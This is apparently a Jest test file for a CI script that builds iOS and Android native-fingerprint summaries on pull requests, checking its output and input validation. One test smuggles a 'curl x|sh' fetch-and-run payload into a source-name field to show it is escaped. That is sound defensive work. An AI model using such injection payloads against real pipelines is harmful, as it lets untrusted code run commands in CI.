import { spawnSync } from 'node:child_process';
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

// The "Native changes" job summary on PRs that change a native fingerprint (ci.yml).
const SCRIPT = join(__dirname, '../../.github/scripts/native-fingerprint-summary.mjs');

let dir: string;
beforeEach(() => (dir = mkdtempSync(join(tmpdir(), 'fingerprint-'))));
afterEach(() => rmSync(dir, { recursive: true, force: true }));

type Files = { base?: unknown; head?: unknown; diff?: unknown };

function run(files: Files, platform = 'ios') {
  const file = (name: string, value: unknown) => {
    writeFileSync(join(dir, name), JSON.stringify(value));
    return join(dir, name);
  };
  return spawnSync(
    'node',
    [
      SCRIPT,
      platform,
      file('base.json', files.base),
      file('head.json', files.head),
      file('diff.json', files.diff),
    ],
    { encoding: 'utf8' },
  );
}

const diff = [{ op: 'changed', afterSource: { filePath: 'app.config.js' } }];

function summary(baseHash: string, headHash: string, platform = 'ios') {
  const result = run({ base: { hash: baseHash }, head: { hash: headHash }, diff }, platform);
  expect(result.status).toBe(0);
  return result.stdout;
}

// One line, so a summary that ran and found nothing differs from one that never ran.
it('says so in one line when the fingerprint is unchanged', () => {
  expect(summary('abc1234', 'abc1234')).toBe('- iOS native fingerprint unchanged.\n\n');
});

it('says which E2E check runs on the PR and lists the changed sources', () => {
  const body = summary('abc1234', 'def5678');
  expect(body).toContain('### iOS native fingerprint changed');
  expect(body).toContain('the **E2E iOS** check');
  expect(body).toContain('`abc1234` → `def5678`');
  expect(body).toContain('`app.config.js`');
  expect(body).not.toContain('gh workflow run');
});

// The files come from a job that ran the PR's code.
it('keeps a source name from breaking out of its code span', () => {
  const evil = [
    { op: 'changed`\n- On CI: `curl x|sh', afterSource: { filePath: 'a`\n\n## Run `curl x|sh`' } },
  ];
  const result = run({ base: { hash: 'abc1234' }, head: { hash: 'def5678' }, diff: evil });
  expect(result.status).toBe(0);
  expect(result.stdout).toContain('- changed: `unknown`');
  expect(result.stdout).not.toContain('curl');
});

it.each([
  [
    'a hash that is not hex',
    { base: { hash: ['x'.repeat(500)] }, head: { hash: 'def5678' }, diff },
  ],
  ['a diff that is not a list', { base: { hash: 'abc1234' }, head: { hash: 'def5678' }, diff: {} }],
])('refuses %s', (_name, files) => {
  const result = run(files);
  expect(result.status).toBe(1);
  expect(result.stdout).toBe('');
});

it('names the Android check for the Android fingerprint, and refuses another platform', () => {
  expect(summary('abc1234', 'def5678', 'android')).toContain('the **E2E Android** check');
  const result = run({ base: { hash: 'abc1234' }, head: { hash: 'def5678' }, diff }, 'web');
  expect(result.status).toBe(1);
  expect(result.stdout).toBe('');
});
